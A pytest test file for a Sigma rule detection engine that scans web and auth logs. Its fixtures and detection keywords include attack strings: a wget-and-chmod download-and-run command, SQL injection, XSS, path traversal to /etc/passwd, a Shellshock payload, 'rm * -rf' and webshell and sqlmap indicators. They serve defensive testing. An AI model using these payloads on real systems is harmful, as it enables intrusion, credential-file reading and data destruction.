import textwrap

import pytest
import yaml

from backend.app.detectors import sigma
from backend.app.detectors.sigma import SigmaError, compile_rule, load_rules, run_sigma, RuleSet


def rule(detection: str, logsource="category: webserver") -> dict:
    return {
        "title": "Test Rule",
        "id": "00000000-0000-0000-0000-000000000001",
        "author": "Jane Doe",
        "level": "high",
        "tags": ["attack.initial-access", "attack.t1190"],
        "logsource": yaml.safe_load("{" + logsource + "}"),
        "detection": yaml.safe_load(textwrap.dedent(detection)),
    }


def web(url="/", method="GET", status="200", ua="Mozilla/5.0", referer="-", ip="192.0.2.1"):
    return {"source": "access.log", "event_type": "WEB_REQUEST", "ip": ip, "url": url, "method": method,
            "status_code": status, "user_agent": ua, "referer": referer, "timestamp": "2026-07-21T10:00:00",
            "raw": f'{ip} - - [21/Jul/2026:10:00:00 +0000] "{method} {url} HTTP/1.1" {status} 1 "{referer}" "{ua}"'}


def auth(raw, process="sshd", event_type="INFO", user="unknown", ip="N/A"):
    return {"source": "auth.log", "process": process, "event_type": event_type, "username": user,
            "ip": ip, "raw": raw, "timestamp": "2026-07-21T10:00:00"}


def matches(r, ev):
    compiled = compile_rule(r)
    return compiled.applies_to(ev) and compiled.matches(ev)


# ── values ───────────────────────────────────────────────────────────────────

def test_plain_value_is_exact_and_case_insensitive():
    r = rule("sel:\n  cs-method: post\ncondition: sel")
    assert matches(r, web(method="POST"))
    assert not matches(r, web(method="POSTX"))


def test_wildcards_and_escapes():
    r = rule("sel:\n  cs-uri-query: '/a*c?'\ncondition: sel")
    assert matches(r, web(url="/abbbcd"))
    assert not matches(r, web(url="/abbbc"))
    literal = rule("sel:\n  cs-uri-query|contains: 'select \\* '\ncondition: sel")
    assert matches(literal, web(url="/q?x=select * from"))
    assert not matches(literal, web(url="/q?x=select a from"))


@pytest.mark.parametrize("mod,url,expected", [
    ("contains", "/x/admin/y", True), ("contains", "/x/y", False),
    ("startswith", "/admin/y", True), ("startswith", "/x/admin", False),
    ("endswith", "/x/admin", True), ("endswith", "/admin/x", False),
])
def test_position_modifiers(mod, url, expected):
    r = rule(f"sel:\n  cs-uri-query|{mod}: admin\ncondition: sel".replace("admin", "/admin" if mod != "contains" else "admin"))
    assert matches(r, web(url=url)) is expected


def test_list_is_or_and_all_is_and():
    any_of = rule("sel:\n  cs-uri-query|contains: [foo, bar]\ncondition: sel")
    all_of = rule("sel:\n  cs-uri-query|contains|all: [foo, bar]\ncondition: sel")
    assert matches(any_of, web(url="/foo"))
    assert not matches(all_of, web(url="/foo"))
    assert matches(all_of, web(url="/foo/bar"))


def test_null_matches_apache_dash_and_numbers_compare_as_text():
    r = rule("sel:\n  cs-referer: null\n  sc-status: 404\ncondition: sel")
    assert matches(r, web(status="404", referer="-"))
    assert not matches(r, web(status="404", referer="https://example.com/"))
    assert not matches(r, web(status="200"))


def test_cased_re_cidr_numeric_exists():
    assert not matches(rule("s:\n  cs-method|cased: get\ncondition: s"), web(method="GET"))
    assert matches(rule("s:\n  cs-uri-query|re: '^/api/v[0-9]+/'\ncondition: s"), web(url="/api/v2/x"))
    assert not matches(rule("s:\n  cs-uri-query|re: '^/API'\ncondition: s"), web(url="/api"))
    assert matches(rule("s:\n  cs-uri-query|re|i: '^/API'\ncondition: s"), web(url="/api"))
    assert matches(rule("s:\n  c-ip|cidr: 192.0.2.0/24\ncondition: s"), web(ip="192.0.2.77"))
    assert not matches(rule("s:\n  c-ip|cidr: 192.0.2.0/24\ncondition: s"), web(ip="198.51.100.1"))
    assert matches(rule("s:\n  sc-status|gte: 500\ncondition: s"), web(status="503"))
    assert matches(rule("s:\n  cs-referer|exists: false\ncondition: s"), web(referer="-"))


def test_keywords_search_raw_line():
    r = rule("keywords:\n  - 'UNION SELECT'\n  - '*wget *; chmod +x*'\ncondition: keywords")
    assert matches(r, web(url="/?id=1%20union select 1"))
    assert not matches(r, web(url="/?id=1"))
    linux = rule("keywords:\n  - '*wget *; chmod +x*'\ncondition: keywords", logsource="product: linux")
    assert matches(linux, auth("sudo: x : COMMAND=bash -c 'wget http://a/k; chmod +x k'", process="sudo"))


# ── conditions ───────────────────────────────────────────────────────────────

SEARCHES = """
a:
  cs-uri-query|contains: aaa
b:
  cs-uri-query|contains: bbb
c:
  cs-uri-query|contains: ccc
_private:
  cs-uri-query|contains: zzz
"""


@pytest.mark.parametrize("condition,url,expected", [
    ("a or b and not c", "/aaa", True),            # not > and > or
    ("a or b and not c", "/bbb/ccc", False),
    ("(a or b) and not c", "/aaa/ccc", False),
    ("1 of a*", "/aaa", True),
    ("all of them", "/aaa/bbb/ccc", True),          # _private excluded from "them"
    ("all of them", "/aaa/bbb", False),
    ("2 of them", "/aaa/ccc", True),
    ("2 of them", "/zzz/aaa", False),
    ("not 1 of them", "/zzz", True),
])
def test_condition_grammar(condition, url, expected):
    assert matches(rule(SEARCHES + f"condition: {condition}"), web(url=url)) is expected


def test_condition_list_is_or():
    r = rule(SEARCHES + "condition:\n  - a\n  - b")
    assert matches(r, web(url="/bbb"))


@pytest.mark.parametrize("detection,reason", [
    ("sel:\n  cs-uri-query: x\ncondition: sel | count() by c-ip > 5", "aggregation"),
    ("sel:\n  cs-uri-query|base64offset: x\ncondition: sel", "modifier"),
    ("sel:\n  Image: x\ncondition: sel", "field 'Image'"),
    ("sel:\n  cs-uri-query: x\ncondition: missing", "unknown search"),
    ("sel:\n  cs-uri-query: x\ncondition: (sel", "parentheses"),
    ("sel:\n  cs-uri-query: x\ncondition: sel and", "ends unexpectedly"),
    ("sel:\n  cs-uri-query: x\ntimeframe: 5m\ncondition: sel", "timeframe"),
])
def test_unsupported_rules_are_refused(detection, reason):
    with pytest.raises(SigmaError, match=reason):
        compile_rule(rule(detection))


@pytest.mark.parametrize("logsource", ["product: windows, category: process_creation",
                                       "category: proxy", "product: linux, service: auditd"])
def test_uncollected_log_sources_are_refused(logsource):
    with pytest.raises(SigmaError, match="not collected"):
        compile_rule(rule("k:\n  - x\ncondition: k", logsource=logsource))


# ── log sources ──────────────────────────────────────────────────────────────

def test_rules_only_see_their_log_source():
    web_rule = rule("k:\n  - 'needle'\ncondition: k")
    assert not matches(web_rule, auth("needle"))
    sshd = rule("k:\n  - 'Corrupted MAC on input'\ncondition: k", logsource="product: linux, service: sshd")
    assert matches(sshd, auth("sshd[1]: Corrupted MAC on input", process="sshd"))
    assert not matches(sshd, auth("cron[1]: Corrupted MAC on input", process="cron"))


# ── loading and alerts ───────────────────────────────────────────────────────

def test_load_rules_reports_skipped_with_reasons(tmp_path):
    good = rule("k:\n  - needle\ncondition: k")
    (tmp_path / "good.yml").write_text(yaml.safe_dump(good))
    bad = rule("sel:\n  cs-uri-query: x\ncondition: sel | count() > 3")
    bad["title"] = "Too Many Requests"
    (tmp_path / "sub").mkdir()
    (tmp_path / "sub" / "bad.yml").write_text(yaml.safe_dump(bad))
    (tmp_path / "broken.yml").write_text("title: [unclosed")
    (tmp_path / "two.yml").write_text(yaml.safe_dump(good) + "---\n" + yaml.safe_dump(good))
    (tmp_path / "README.md").write_text("not a rule")

    rs = load_rules(str(tmp_path))
    assert [r.title for r in rs.rules] == ["Test Rule"]
    reasons = {s.path: s.reason for s in rs.skipped}
    assert set(reasons) == {"sub/bad.yml", "broken.yml", "two.yml"}
    assert "aggregation" in reasons["sub/bad.yml"]
    assert "multi-document" in reasons["two.yml"]
    assert next(s for s in rs.skipped if s.path == "sub/bad.yml").title == "Too Many Requests"


def test_alerts_group_by_ip_and_credit_the_author():
    rs = RuleSet(rules=[compile_rule(rule("k:\n  - 'evil'\ncondition: k"))])
    events = [web(url="/evil1", ip="192.0.2.1"), web(url="/evil2", ip="192.0.2.1"),
              web(url="/evil3", ip="192.0.2.2"), web(url="/fine", ip="192.0.2.3")]
    alerts = run_sigma(events, rs)
    assert sorted(a["source_ip"] for a in alerts) == ["192.0.2.1", "192.0.2.2"]
    a = next(a for a in alerts if a["source_ip"] == "192.0.2.1")
    assert "Matched 2 event(s)" in a["description"]
    assert "by Jane Doe" in a["description"] and "DRL 1.1" in a["description"]
    assert a["severity"] == "HIGH"
    assert a["mitre_technique_id"] == "T1190"
    assert a["mitre_tactic"] == "Initial Access"
    assert a["rule_id"] == "sigma:00000000-0000-0000-0000-000000000001"


def test_actor_username_only_from_login_or_sudo_events():
    rs = RuleSet(rules=[compile_rule(rule("k:\n  - 'chmod'\ncondition: k", logsource="product: linux"))])
    sudo = auth("sudo: deploy : COMMAND=chmod +x x", process="sudo", event_type="PRIVILEGE_ESCALATION", user="deploy")
    failed = auth("sshd: chmod Failed password for root", event_type="FAILED_LOGIN", user="root", ip="192.0.2.9")
    by_ip = {a["source_ip"]: a for a in run_sigma([sudo, failed], rs)}
    assert by_ip["N/A"]["username"] == "deploy"
    assert by_ip["192.0.2.9"]["username"] is None   # targeted account, not an actor


# ── bundled SigmaHQ rules ────────────────────────────────────────────────────

def test_all_bundled_rules_load():
    rs = load_rules()
    assert len(rs.rules) == 23
    assert rs.skipped == []
    assert all(r.author and r.author != "unknown author" for r in rs.rules)


@pytest.mark.parametrize("title,event,expected", [
    ("SQL Injection Strings In URI", web(url="/p?id=1%20UNION%20SELECT%201"), True),
    ("SQL Injection Strings In URI", web(url="/p?id=1%20UNION%20SELECT%201", status="404"), False),
    ("SQL Injection Strings In URI", web(url="/p?id=1%20UNION%20SELECT%201", method="POST"), False),
    ("Cross Site Scripting Strings", web(url="/s?q=%3Cscript%3Ealert(1)"), True),
    ("Path Traversal Exploitation Attempts", web(url="/f?file=../../../etc/passwd"), True),
    ("Suspicious User-Agents Related To Recon Tools", web(ua="sqlmap/1.8.4#stable"), True),
    ("Suspicious User-Agents Related To Recon Tools", web(ua="Mozilla/5.0 (X11; Linux)"), False),
    ("Webshell ReGeorg Detection Via Web Logs", web(url="/t.jsp?cmd=connect", method="POST", ua="-"), True),
    ("Webshell ReGeorg Detection Via Web Logs", web(url="/t.jsp?cmd=connect", method="POST"), False),
    ("Shellshock Expression", auth("x () { :; }; /bin/cat /etc/passwd", process="sshd"), True),
    ("Relevant ClamAV Message", auth("/tmp/x: Unix.Trojan.Mirai-1 FOUND", process="clamd"), True),
    ("Relevant ClamAV Message", auth("/tmp/x: Unix.Trojan.Mirai-1 FOUND", process="sshd"), False),
    ("Privileged User Has Been Created", auth("new user: name=x, UID=0, GID=0, home=/root", process="useradd"), True),
    ("Privileged User Has Been Created", auth("new user: name=x, UID=1001, GID=1001, home=/home/x", process="useradd"), False),
])
def test_bundled_rules_on_known_inputs(title, event, expected):
    r = next(r for r in load_rules().rules if r.title == title)
    assert (r.applies_to(event) and r.matches(event)) is expected


def test_sigma_can_be_disabled(monkeypatch):
    from backend.app.detectors.engine import run_detection
    events = [web(url="/s?q=%3Cscript%3Ealert(1)", ua="sqlmap/1.8")]
    assert any(a["rule_id"].startswith("sigma:") for a in run_detection(events))
    monkeypatch.setenv("SIGMA_ENABLED", "false")
    assert not any(a["rule_id"].startswith("sigma:") for a in run_detection(events))


def test_keyword_outer_wildcards_are_dropped_but_escaped_ones_kept():
    r = rule("k:\n  - '*chmod +x*'\n  - 'rm \\*'\ncondition: k", logsource="product: linux")
    assert matches(r, auth("sudo: x : COMMAND=chmod +x k"))
    assert matches(r, auth("sudo: x : COMMAND=rm * -rf"))
    assert not matches(r, auth("sudo: x : COMMAND=rm -rf"))


def test_keyword_search_stays_linear_on_long_lines():
    import time
    rs = load_rules()
    long_line = auth("sshd[1]: " + "a" * 20000)
    start = time.perf_counter()
    for r in rs.rules:
        r.applies_to(long_line) and r.matches(long_line)
    assert time.perf_counter() - start < 0.5
